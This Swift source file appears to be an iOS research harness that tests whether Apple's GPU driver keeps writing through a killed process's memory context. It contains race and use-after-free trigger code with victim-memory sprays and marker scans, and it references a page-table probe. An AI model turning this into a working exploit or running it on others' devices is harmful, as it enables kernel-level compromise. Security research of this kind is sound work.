import Foundation
import Combine
import Darwin
import Metal
import UIKit

final class GPURaceHarness: ObservableObject {
    @Published var lines: [String] = []
    @Published var running = false

    private let work = DispatchQueue(label: "lara.gpu.race", qos: .userInitiated)

    // Per-run probe log. A fresh timestamped file avoids the B64/B65 failure
    // where the old file stayed at the previous run's content.
    private var agxLogPath = ""

    // Tuned so the kernel is still spinning when the task is reaped and the
    // observer releases `go` ~250 ms later. If the kernel times out first the
    // result says so instead of silently looking like a negative.
    private let spinLimit: UInt32 = 1_500_000_000

    func run() {
        guard !running else { return }
        running = true
        lines.removeAll()
        work.async { [weak self] in
            guard let self else { return }
            self.runSpawned()
            DispatchQueue.main.async { self.running = false }
        }
    }

    // Read-only AGXUAT page-table probe: locate the live
    // AGXUnifiedAddressTranslator and dump the L1/L2/L3/PTE for two 16 KB
    // Metal buffers. Never writes a PTE.
    // step: 1 S1 IPC, 2 S2a ports, 3 S2b C2 objects, 4 S2c ASC/DART, 5 S3.
    func runAGXUATProbe(step: Int = 5) {
        guard !running else { return }
        running = true
        lines.removeAll()

        // A fresh file per run. The old fixed path silently kept stale
        // content, which made B64/B65 runs unreadable.
        let mediaRoot = "/var/mobile/Media"
        let stamp = String(Int(Date().timeIntervalSince1970 * 1000))
        let name = "lara_probe_\(stamp)_s\(step).log"
        let candidates = [
            mediaRoot + "/" + name,
            NSHomeDirectory() + "/Documents/" + name,
            NSTemporaryDirectory() + name,
        ]
        var chosen = ""
        for p in candidates {
            _ = FileManager.default.createFile(atPath: p, contents: Data())
            if let fh = FileHandle(forWritingAtPath: p) {
                let ts = ISO8601DateFormatter().string(from: Date())
                let header = "[\(ts)] LOG: start file=\(p) step=\(step)\n"
                fh.write(Data(header.utf8))
                fh.synchronizeFile()
                fh.closeFile()
                chosen = p
                break
            }
        }
        if chosen.isEmpty {
            // Keep a path so per-line writes still report the failure site.
            chosen = candidates[0]
        }
        agxLogPath = chosen
        // Make the newest path discoverable without guessing the timestamp.
        let latest = mediaRoot + "/lara_probe_latest.txt"
        try? Data((chosen + "\n").utf8).write(to: URL(fileURLWithPath: latest))
        appendAGXUATLog("LOG: path=\(chosen) step=\(step) afc=/\(name)")

        work.async { [weak self] in
            guard let self else { return }
            AGXUATProbe(emit: { [weak self] line in
                guard let self else { return }
                self.emit(line)
                self.appendAGXUATLog(line)
            }).run(step: step)
            DispatchQueue.main.async { self.running = false }
        }
    }

    private func appendAGXUATLog(_ line: String) {
        guard !agxLogPath.isEmpty else { return }
        let ts = ISO8601DateFormatter().string(from: Date())
        let data = Data("[\(ts)] \(line)\n".utf8)
        if let fh = FileHandle(forWritingAtPath: agxLogPath) {
            fh.seekToEndOfFile()
            fh.write(data)
            // A kernel panic loses dirty page cache; force the line to disk
            // so the probe log survives the deliberate DART write test.
            fh.synchronizeFile()
            fh.closeFile()
        } else {
            try? data.write(to: URL(fileURLWithPath: agxLogPath))
        }
    }

    func sanity() {
        guard !running else { return }
        running = true
        lines.removeAll()
        DispatchQueue.main.async { [weak self] in
            guard let self else { return }
            self.runSanity()
            self.running = false
        }
    }

    private func emit(_ s: String) {
        NSLog("[gpu-race] %@", s)
        DispatchQueue.main.async { self.lines.append(s) }
    }

    private func nowNs() -> UInt64 { DispatchTime.now().uptimeNanoseconds }

    private func ms(_ ns: UInt64) -> String {
        String(format: "%.1f", Double(ns) / 1_000_000.0)
    }

    private func metallibPath() -> String {
        let dir = Bundle.main.privateFrameworksPath
            ?? (Bundle.main.bundlePath + "/Frameworks")
        return dir + "/gpuworker.metallib"
    }

    private func runSanity() {
        guard let dev = MTLCreateSystemDefaultDevice() else {
            emit("SANITY: no Metal device")
            return
        }
        guard let queue = dev.makeCommandQueue() else {
            emit("SANITY: no command queue")
            return
        }
        let libPath = metallibPath()
        guard let lib = try? dev.makeLibrary(URL: URL(fileURLWithPath: libPath)) else {
            emit("SANITY: cannot load \(libPath)")
            return
        }
        guard let fn = lib.makeFunction(name: "canary") else {
            emit("SANITY: no canary function")
            return
        }
        guard let pso = try? dev.makeComputePipelineState(function: fn) else {
            emit("SANITY: no pipeline state")
            return
        }

        let path = NSTemporaryDirectory() + "gpu_sanity.bin"
        unlink(path)
        guard let base = gpu_canary_map(path) else {
            emit("SANITY: mmap failed")
            return
        }
        defer { gpu_canary_unmap(base) }

        gpu_canary_reset(base)
        gpu_canary_set(base, 1, 1) // go immediately

        guard let buf = dev.makeBuffer(bytesNoCopy: base,
                                       length: Int(GPU_CANARY_BYTES),
                                       options: .storageModeShared,
                                       deallocator: nil) else {
            emit("SANITY: newBufferWithBytesNoCopy failed (file-backed pages rejected)")
            return
        }
        guard let cb = queue.makeCommandBuffer(),
              let enc = cb.makeComputeCommandEncoder() else {
            emit("SANITY: no command buffer")
            return
        }

        enc.setComputePipelineState(pso)
        enc.setBuffer(buf, offset: 0, index: 0)
        var lim: UInt32 = 1_000_000
        withUnsafeBytes(of: &lim) { enc.setBytes($0.baseAddress!, length: 4, index: 1) }
        enc.dispatchThreadgroups(MTLSize(width: 1, height: 1, depth: 1),
                                 threadsPerThreadgroup: MTLSize(width: 1, height: 1, depth: 1))
        enc.endEncoding()
        cb.commit()
        cb.waitUntilCompleted()

        emit("SANITY started=\(gpu_canary_get(base, 0)) marker=\(gpu_canary_get(base, 2)) done=\(gpu_canary_get(base, 3)) timeout=\(gpu_canary_get(base, 4))")
    }

    private func spawnHelper(_ helper: String, shared: String, lib: String, pid: inout pid_t) -> Int32 {
        var argv: [UnsafeMutablePointer<CChar>?] = [
            strdup(helper),
            strdup(shared),
            strdup(String(spinLimit)),
            strdup(lib),
            nil
        ]
        defer { for p in argv { if let p { free(p) } } }

        var fa: posix_spawn_file_actions_t?
        var attr: posix_spawnattr_t?
        posix_spawn_file_actions_init(&fa)
        posix_spawnattr_init(&attr)
        defer {
            posix_spawn_file_actions_destroy(&fa)
            posix_spawnattr_destroy(&attr)
        }

        return helper.withCString { helperC in
            argv.withUnsafeMutableBufferPointer { buf in
                posix_spawn(&pid, helperC, &fa, &attr, buf.baseAddress, environ)
            }
        }
    }

    // Runs in a forked child. Keep this free of logging, dispatch and ARC-heavy
    // work: the child inherits a snapshot of a multithreaded process, so a
    // driver lock held by another thread would deadlock it. alarm() bounds that.
    private func runChild(base: UnsafeMutableRawPointer, lib: String) {
        _ = alarm(6)
        guard let dev = MTLCreateSystemDefaultDevice() else {
            gpu_canary_set(base, 7, 0xC1); _exit(0xC1)
        }
        guard let queue = dev.makeCommandQueue() else {
            gpu_canary_set(base, 7, 0xC2); _exit(0xC2)
        }
        guard let library = try? dev.makeLibrary(URL: URL(fileURLWithPath: lib)) else {
            gpu_canary_set(base, 7, 0xC3); _exit(0xC3)
        }
        guard let fn = library.makeFunction(name: "canary") else {
            gpu_canary_set(base, 7, 0xC4); _exit(0xC4)
        }
        guard let pso = try? dev.makeComputePipelineState(function: fn) else {
            gpu_canary_set(base, 7, 0xC5); _exit(0xC5)
        }
        guard let buf = dev.makeBuffer(bytesNoCopy: base,
                                       length: Int(GPU_CANARY_BYTES),
                                       options: .storageModeShared,
                                       deallocator: nil) else {
            gpu_canary_set(base, 7, 0xC6); _exit(0xC6)
        }
        guard let cb = queue.makeCommandBuffer(),
              let enc = cb.makeComputeCommandEncoder() else {
            gpu_canary_set(base, 7, 0xC7); _exit(0xC7)
        }
        enc.setComputePipelineState(pso)
        enc.setBuffer(buf, offset: 0, index: 0)
        var lim = spinLimit
        withUnsafeBytes(of: &lim) { enc.setBytes($0.baseAddress!, length: 4, index: 1) }
        enc.dispatchThreadgroups(MTLSize(width: 1, height: 1, depth: 1),
                                 threadsPerThreadgroup: MTLSize(width: 1, height: 1, depth: 1))
        enc.endEncoding()
        cb.commit()
        gpu_canary_set(base, 5, 1)
        for _ in 0..<100 {
            if gpu_canary_get(base, 0) != 0 { break }
            usleep(100)
        }
        _exit(0)
    }

    private func runSpawned() {
        let helper = (Bundle.main.privateFrameworksPath
                      ?? (Bundle.main.bundlePath + "/Frameworks")) + "/gpuworker"
        let lib = metallibPath()

        guard FileManager.default.fileExists(atPath: helper) else {
            emit("ERROR: helper missing: \(helper)")
            return
        }

        let path = NSTemporaryDirectory() + "gpu_canary.bin"
        unlink(path)
        guard let base = gpu_canary_map(path) else {
            emit("ERROR: mmap failed for \(path)")
            return
        }
        defer { gpu_canary_unmap(base) }

        gpu_canary_reset(base)
        emit("helper \(helper)")
        emit("metallib \(lib)")
        emit("shared \(path)")

        // iLoader re-signs the bundle and can drop the executable bit on a
        // nested helper. Try chmod in place, then fall back to a writable
        // copy in the app's tmp directory (the Mach-O signature travels with
        // the file; only the path changes).
        if !FileManager.default.isExecutableFile(atPath: helper) {
            let r = chmod(helper, 0o755)
            emit("helper not executable; chmod rc=\(r) errno=\(errno)")
        }

        let spawnNs = nowNs()
        var pid: pid_t = 0
        var usedHelper = helper
        var usedLib = lib
        var rc = spawnHelper(usedHelper, shared: path, lib: usedLib, pid: &pid)

        if rc != 0 {
            emit("spawn in place rc=\(rc) errno=\(errno); trying tmp copy")
            let tmpDir = NSTemporaryDirectory()
            let tmpHelper = tmpDir + "gpuworker"
            let tmpLib = tmpDir + "gpuworker.metallib"
            try? FileManager.default.removeItem(atPath: tmpHelper)
            try? FileManager.default.removeItem(atPath: tmpLib)
            do {
                try FileManager.default.copyItem(atPath: helper, toPath: tmpHelper)
                try FileManager.default.copyItem(atPath: lib, toPath: tmpLib)
                _ = chmod(tmpHelper, 0o755)
                usedHelper = tmpHelper
                usedLib = tmpLib
                emit("using tmp helper \(tmpHelper)")
                rc = spawnHelper(usedHelper, shared: path, lib: usedLib, pid: &pid)
            } catch {
                emit("tmp copy failed: \(error)")
            }
        }

        if rc != 0 {
            emit("posix_spawn failed rc=\(rc); use the share-extension path")
        }

        if rc != 0 {
            emit("ERROR: posix_spawn rc=\(rc) errno=\(errno) (\(String(cString: strerror(errno))))")
            return
        }
        emit("spawned pid \(pid) using \(usedHelper)")

        var sawStarted = false
        var status: Int32 = 0
        var reaped = false

        while nowNs() - spawnNs < 5_000_000_000 {
            if gpu_canary_get(base, 0) != 0 { sawStarted = true }
            let r = waitpid(pid, &status, WNOHANG)
            if r == pid { reaped = true; break }
            if r < 0 { break }
            usleep(1_000)
        }
        if !reaped {
            kill(pid, SIGKILL)
            status = 0
            _ = waitpid(pid, &status, 0)
            emit("helper did not exit; killed")
        }

        let deathNs = nowNs()
        if !sawStarted && gpu_canary_get(base, 0) != 0 { sawStarted = true }
        emit("helper gone +\(ms(deathNs - spawnNs)) ms status=\(status) started=\(sawStarted ? 1 : 0)")
        emit("helper_ready=\(gpu_canary_get(base, 6)) submitted=\(gpu_canary_get(base, 5)) helper_exit=\(gpu_canary_get(base, 7))")

        // Let the task teardown (and therefore the UAT context removal) land.
        usleep(250_000)

        let goNs = nowNs()
        gpu_canary_set(base, 1, 1)
        emit("go set +\(ms(goNs - deathNs)) ms after death")

        var marker = false
        while nowNs() - goNs < 10_000_000_000 {
            if gpu_canary_get(base, 2) != 0 { marker = true; break }
            if gpu_canary_get(base, 3) != 0 { break }
            usleep(2_000)
        }

        let started = gpu_canary_get(base, 0)
        let done = gpu_canary_get(base, 3)
        let timeout = gpu_canary_get(base, 4)

        emit("RESULT started=\(started) marker=\(marker ? 1 : 0) done=\(done) timeout=\(timeout)")
        if marker {
            emit("VERDICT: RACE FIRED — GPU wrote through the dead task's context after go")
        } else if started == 0 {
            emit("VERDICT: INVALID — kernel never started; submit or Metal setup failed")
        } else if timeout != 0 {
            emit("VERDICT: INCONCLUSIVE — kernel timed out before go (raise spinLimit)")
        } else {
            emit("VERDICT: NO LATE WRITE — translation was gone or the driver quiesced the context")
        }
    }

    // The only second-process path iOS allows a sandboxed host: a system
    // extension. The share sheet is the trigger; the user taps "GPU Canary".
    func runViaExtension() {
        guard !running else { return }
        running = true
        lines.removeAll()

        guard let path = appGroupFile() else {
            emit("ERROR: app group container unavailable (group entitlement not granted)")
            running = false
            return
        }
        unlink(path)
        guard let base = gpu_canary_map(path) else {
            emit("ERROR: mmap failed \(path)")
            running = false
            return
        }
        gpu_canary_reset(base)
        gpu_canary_set(base, 9, 2) // 0.4 s canary path
        emit("shared \(path)")

        let lockPath = appGroupLockFile()
        let lockFd: Int32
        if let lp = lockPath {
            lockFd = lp.withCString { open($0, O_CREAT | O_RDWR, 0o644) }
        } else {
            lockFd = -1
        }
        emit("lock \(lockPath ?? "unavailable") fd=\(lockFd)")

        DispatchQueue.main.async { [weak self] in
            guard let self else { return }
            guard let scene = UIApplication.shared.connectedScenes
                    .compactMap({ $0 as? UIWindowScene }).first,
                  let root = scene.keyWindow?.rootViewController else {
                self.emit("ERROR: no presenter for share sheet")
                gpu_canary_unmap(base)
                self.running = false
                return
            }
            let vc = UIActivityViewController(activityItems: ["gpu"], applicationActivities: nil)
            vc.completionWithItemsHandler = { _, _, _, _ in
                self.emit("share sheet dismissed")
            }
            root.present(vc, animated: true)
        }

        work.async { [weak self] in
            guard let self else { return }
            let start = self.nowNs()
            var submitted = false
            while self.nowNs() - start < 30_000_000_000 {
                if gpu_canary_get(base, 5) != 0 { submitted = true; break }
                usleep(10_000)
            }
            self.emit("submitted=\(submitted ? 1 : 0) helper_ready=\(gpu_canary_get(base, 6)) pid=\(gpu_canary_get(base, 8))")
            if !submitted {
                self.emit("VERDICT: INVALID — extension never submitted (was GPU Canary tapped?)")
                if lockFd >= 0 { close(lockFd) }
                gpu_canary_unmap(base)
                DispatchQueue.main.async { self.running = false }
                return
            }

            // The extension holds an exclusive flock for its whole life. The
            // kernel drops it when the task exits, so taking the lock here is
            // proof the extension process is gone before `go` is written.
            var dead = false
            if lockFd >= 0 {
                let lockStart = self.nowNs()
                while self.nowNs() - lockStart < 10_000_000_000 {
                    if flock(lockFd, LOCK_EX | LOCK_NB) == 0 { dead = true; break }
                    usleep(5_000)
                }
                self.emit("lock released=\(dead ? 1 : 0) +\(self.ms(self.nowNs() - lockStart)) ms after submitted")
            }
            if dead {
                usleep(400_000) // task teardown / UAT context removal grace
            } else {
                self.emit("WARN: lock not observed; falling back to 0.8s")
                usleep(800_000)
            }

            let goNs = self.nowNs()
            gpu_canary_set(base, 1, 1)
            self.emit("go set")

            var marker = false
            while self.nowNs() - goNs < 10_000_000_000 {
                if gpu_canary_get(base, 2) != 0 { marker = true; break }
                if gpu_canary_get(base, 3) != 0 { break }
                usleep(2_000)
            }

            let started = gpu_canary_get(base, 0)
            let done = gpu_canary_get(base, 3)
            let timeout = gpu_canary_get(base, 4)
            let exitCode = gpu_canary_get(base, 7)

            self.emit("RESULT started=\(started) marker=\(marker ? 1 : 0) done=\(done) timeout=\(timeout) helper_exit=\(exitCode)")
            if marker {
                self.emit("VERDICT: RACE FIRED — GPU wrote through the dead extension task's context after go")
            } else if started == 0 {
                self.emit("VERDICT: INVALID — kernel never started (helper_exit=\(exitCode))")
            } else if timeout != 0 {
                self.emit("VERDICT: INCONCLUSIVE — kernel timed out before go")
            } else {
                self.emit("VERDICT: NO LATE WRITE — translation was gone or the driver quiesced the context")
            }
            if lockFd >= 0 { close(lockFd) }
            gpu_canary_unmap(base)
            DispatchQueue.main.async { self.running = false }
        }
    }

    // B0: gate and target are both app-group files; validates the split.
    func runUAFShared() { runUAF(mode: 0) }

    // B1: target is client-only anonymous; freed at client death, then the
    // host allocates a victim pool and scans it for the marker.
    func runUAFFreed() { runUAF(mode: 1) }

    // B1.1: target is a host-controlled file the host never maps; after the
    // client dies the host unlinks it and allocates 16 KB victim chunks.
    func runUAFB11() { runUAF(mode: 3) }

    // B1.2: anonymous client-only target + 16 KB victim chunks. No file cache,
    // so a miss points at in-flight page retention rather than allocator.
    func runUAFB12() { runUAF(mode: 4) }

    // B1.3: file target kept and mapped after done, to see whether the GPU
    // target write landed at all (translation survived / page retained).
    func runUAFB13() { runUAF(mode: 5) }

    // B4: unretained command buffer; the client drops the target buffer and
    // munmaps it immediately after commit, before the GPU writes.
    func runUAFB4() { runUAF(mode: 6) }

    // B5: retained gate, target referenced through an argument buffer (not
    // retained); the client waits for `started`, then frees the target.
    func runUAFB5() { runUAF(mode: 7) }

    private func runUAF(mode: UInt32) {
        guard !running else { return }
        running = true
        lines.removeAll()

        guard let gatePath = appGroupFile() else {
            emit("ERROR: app group container unavailable (group entitlement not granted)")
            running = false
            return
        }
        unlink(gatePath)
        guard let gate = gpu_canary_map(gatePath) else {
            emit("ERROR: mmap failed \(gatePath)")
            running = false
            return
        }
        gpu_canary_reset(gate)
        gpu_canary_set(gate, 9, mode)
        emit("mode \(mode) gate \(gatePath)")

        var sharedTarget: UnsafeMutableRawPointer? = nil
        var fileTargetPath: String? = nil
        if mode == 0 {
            guard let tp = appGroupTargetFile() else {
                emit("ERROR: no target path")
                gpu_canary_unmap(gate); running = false; return
            }
            unlink(tp)
            guard let tb = gpu_canary_map(tp) else {
                emit("ERROR: target mmap failed \(tp)")
                gpu_canary_unmap(gate); running = false; return
            }
            gpu_canary_reset(tb)
            sharedTarget = tb
            emit("target \(tp) shared")
        } else if mode == 3 || mode == 5 {
            guard let tp = appGroupTargetFile() else {
                emit("ERROR: no target path")
                gpu_canary_unmap(gate); running = false; return
            }
            unlink(tp)
            guard createTargetFile(tp) else {
                emit("ERROR: target create failed \(tp)")
                gpu_canary_unmap(gate); running = false; return
            }
            fileTargetPath = tp
            emit("target \(tp) file (host unmapped)")
        } else {
            emit("target anonymous; freed at client death")
        }

        let lockPath = appGroupLockFile()
        let lockFd: Int32
        if let lp = lockPath {
            lockFd = lp.withCString { open($0, O_CREAT | O_RDWR, 0o644) }
        } else {
            lockFd = -1
        }
        emit("lock \(lockPath ?? "unavailable") fd=\(lockFd)")

        DispatchQueue.main.async { [weak self] in
            guard let self else { return }
            guard let scene = UIApplication.shared.connectedScenes
                    .compactMap({ $0 as? UIWindowScene }).first,
                  let root = scene.keyWindow?.rootViewController else {
                self.emit("ERROR: no presenter for share sheet")
                gpu_canary_unmap(gate)
                if let t = sharedTarget { gpu_canary_unmap(t) }
                self.running = false
                return
            }
            let vc = UIActivityViewController(activityItems: ["gpu"], applicationActivities: nil)
            vc.completionWithItemsHandler = { _, _, _, _ in
                self.emit("share sheet dismissed")
            }
            root.present(vc, animated: true)
        }

        work.async { [weak self] in
            guard let self else { return }
            let start = self.nowNs()
            var submitted = false
            while self.nowNs() - start < 30_000_000_000 {
                if gpu_canary_get(gate, 5) != 0 { submitted = true; break }
                usleep(10_000)
            }
            self.emit("submitted=\(submitted ? 1 : 0) helper_ready=\(gpu_canary_get(gate, 6)) pid=\(gpu_canary_get(gate, 8))")
            if !submitted {
                self.emit("VERDICT: INVALID — extension never submitted")
                if lockFd >= 0 { close(lockFd) }
                gpu_canary_unmap(gate)
                if let t = sharedTarget { gpu_canary_unmap(t) }
                DispatchQueue.main.async { self.running = false }
                return
            }

            var dead = false
            if lockFd >= 0 {
                let lockStart = self.nowNs()
                while self.nowNs() - lockStart < 10_000_000_000 {
                    if flock(lockFd, LOCK_EX | LOCK_NB) == 0 { dead = true; break }
                    usleep(5_000)
                }
                self.emit("lock released=\(dead ? 1 : 0) +\(self.ms(self.nowNs() - lockStart)) ms after submitted")
            }
            let deathNs = self.nowNs()
            if !dead {
                self.emit("WARN: lock not observed; using 0.8s fallback")
            }

            let poolSize = 64 * 1024 * 1024
            var pool: UnsafeMutableRawPointer? = nil
            let chunkSize = Int(GPU_CANARY_BYTES)
            let chunkCount = 4096
            var chunks: [UnsafeMutableRawPointer] = []
            if mode == 1 {
                pool = mmap(nil, poolSize, PROT_READ | PROT_WRITE,
                            MAP_PRIVATE | MAP_ANON, -1, 0)
                if let p = pool {
                    memset(p, 0x41, poolSize)
                    self.emit("victim pool \(poolSize / (1024 * 1024)) MB filled")
                } else {
                    self.emit("ERROR: victim pool mmap failed")
                }
            } else if mode == 3 || mode == 4 || mode == 6 || mode == 7 {
                let ready = gpu_canary_get(gate, 2)
                self.emit("target_ready gate=0x\(String(ready, radix: 16))")
                if mode == 3, let tp = fileTargetPath {
                    unlink(tp)
                }
                chunks.reserveCapacity(chunkCount)
                for _ in 0..<chunkCount {
                    if let p = mmap(nil, chunkSize, PROT_READ | PROT_WRITE,
                                    MAP_PRIVATE | MAP_ANON, -1, 0) {
                        memset(p, 0x41, chunkSize)
                        chunks.append(p)
                    }
                }
                self.emit("chunk pool \(chunks.count) x 16 KB")
            }

            // Keep the gate spin short; 2 s+ trips the GPU firmware lockup.
            let elapsed = self.nowNs() - deathNs
            if elapsed < 400_000_000 {
                usleep(useconds_t((400_000_000 - elapsed) / 1000))
            }
            gpu_canary_set(gate, 1, 1)
            self.emit("go +\(self.ms(self.nowNs() - deathNs)) ms after death")

            let pollStart = self.nowNs()
            while self.nowNs() - pollStart < 5_000_000_000 {
                if gpu_canary_get(gate, 3) != 0 { break }
                usleep(2_000)
            }

            let started = gpu_canary_get(gate, 0)
            let done = gpu_canary_get(gate, 3)
            let timeout = gpu_canary_get(gate, 4)
            let exitCode = gpu_canary_get(gate, 7)

            if mode == 0 {
                let m = gpu_canary_get(sharedTarget!, 0)
                self.emit("RESULT started=\(started) done=\(done) timeout=\(timeout) helper_exit=\(exitCode) target=0x\(String(m, radix: 16))")
                if m == 0xdeadbeef {
                    self.emit("VERDICT: SPLIT TARGET RECEIVED WRITE — second-buffer translation survived")
                } else if done == 0 {
                    self.emit("VERDICT: INCONCLUSIVE — kernel did not complete")
                } else {
                    self.emit("VERDICT: NO TARGET WRITE — split-buffer path failed")
                }
            } else if mode == 3 || mode == 4 || mode == 6 || mode == 7 {
                var foundAt = -1
                for (i, p) in chunks.enumerated() {
                    let words = p.bindMemory(to: UInt32.self, capacity: chunkSize / 4)
                    for j in 0..<(chunkSize / 4) {
                        if words[j] == 0xdeadbeef {
                            foundAt = i * chunkSize + j * 4
                            break
                        }
                    }
                    if foundAt >= 0 { break }
                }
                let ready = gpu_canary_get(gate, 2)
                self.emit("RESULT started=\(started) done=\(done) timeout=\(timeout) helper_exit=\(exitCode) target_ready=0x\(String(ready, radix: 16)) marker_in_chunks=\(foundAt >= 0 ? 1 : 0) at=\(foundAt)")
                if foundAt >= 0 {
                    self.emit("VERDICT: UAF FIRED — GPU wrote into a post-death 16 KB victim chunk at +\(foundAt)")
                } else if done == 0 {
                    self.emit("VERDICT: INCONCLUSIVE — kernel did not complete (GPU reset/lockup)")
                } else {
                    self.emit("VERDICT: NO UAF MARKER — target pages retained/pinned or not reused")
                }
            } else if mode == 5 {
                var t0: UInt32 = 0
                var t1: UInt32 = 0
                if let tp = fileTargetPath {
                    (t0, t1) = readTargetWords(tp)
                    unlink(tp)
                }
                let ready = gpu_canary_get(gate, 2)
                self.emit("RESULT started=\(started) done=\(done) timeout=\(timeout) helper_exit=\(exitCode) target_ready=0x\(String(ready, radix: 16)) target0=0x\(String(t0, radix: 16)) target1=0x\(String(t1, radix: 16))")
                if t0 == 0xdeadbeef {
                    self.emit("VERDICT: TARGET WRITE LANDED — translation survived; page retained (not freed/reused)")
                } else if t1 == 0xC0FFEE11 {
                    self.emit("VERDICT: TARGET READABLE BUT GPU WRITE MISSING — client-only target translation lost")
                } else if done == 0 {
                    self.emit("VERDICT: INCONCLUSIVE — kernel did not complete")
                } else {
                    self.emit("VERDICT: NO TARGET WRITE — translation lost or page invalidated")
                }
            } else {
                var found = false
                var foundAt = -1
                if let p = pool {
                    let count = poolSize / 4
                    let words = p.bindMemory(to: UInt32.self, capacity: count)
                    for i in 0..<count {
                        if words[i] == 0xdeadbeef {
                            found = true
                            foundAt = i * 4
                            break
                        }
                    }
                }
                self.emit("RESULT started=\(started) done=\(done) timeout=\(timeout) helper_exit=\(exitCode) marker_in_pool=\(found ? 1 : 0) at=\(foundAt)")
                if found {
                    self.emit("VERDICT: UAF FIRED — GPU wrote into the host's post-death allocation at pool +\(foundAt)")
                } else if done == 0 {
                    self.emit("VERDICT: INCONCLUSIVE — kernel did not complete (GPU reset/lockup)")
                } else {
                    self.emit("VERDICT: NO UAF MARKER — target page not reused/pinned or translation lost")
                }
            }

            if let p = pool { munmap(p, poolSize) }
            for p in chunks { munmap(p, chunkSize) }
            if let t = sharedTarget { gpu_canary_unmap(t) }
            if lockFd >= 0 { close(lockFd) }
            gpu_canary_unmap(gate)
            DispatchQueue.main.async { self.running = false }
        }
    }

    private func readTargetWords(_ path: String) -> (UInt32, UInt32) {
        var w0: UInt32 = 0
        var w1: UInt32 = 0
        path.withCString { p in
            let fd = open(p, O_RDONLY)
            if fd < 0 { return }
            let m = mmap(nil, Int(GPU_CANARY_BYTES), PROT_READ, MAP_SHARED, fd, 0)
            close(fd)
            if let m = m, m != MAP_FAILED {
                let words = m.bindMemory(to: UInt32.self, capacity: Int(GPU_CANARY_BYTES) / 4)
                w0 = words[0]
                w1 = words[1]
                munmap(m, Int(GPU_CANARY_BYTES))
            }
        }
        return (w0, w1)
    }

    private func createTargetFile(_ path: String) -> Bool {
        var ok = false
        path.withCString { p in
            let fd = open(p, O_CREAT | O_RDWR, 0o644)
            if fd < 0 { return }
            ok = ftruncate(fd, off_t(GPU_CANARY_BYTES)) == 0
            close(fd)
        }
        return ok
    }

    private func appGroupTargetFile() -> String? {
        guard let dir = FileManager.default.containerURL(
            forSecurityApplicationGroupIdentifier: "group.com.roooot.lara.AMZ9N7PASY") else {
            return nil
        }
        return dir.appendingPathComponent("gpu_canary_target.bin").path
    }

    private func appGroupLockFile() -> String? {
        guard let dir = FileManager.default.containerURL(
            forSecurityApplicationGroupIdentifier: "group.com.roooot.lara.AMZ9N7PASY") else {
            return nil
        }
        return dir.appendingPathComponent("gpu_canary.lock").path
    }

    private func appGroupFile() -> String? {
        guard let dir = FileManager.default.containerURL(
            forSecurityApplicationGroupIdentifier: "group.com.roooot.lara.AMZ9N7PASY") else {
            return nil
        }
        return dir.appendingPathComponent("gpu_canary.bin").path
    }
}
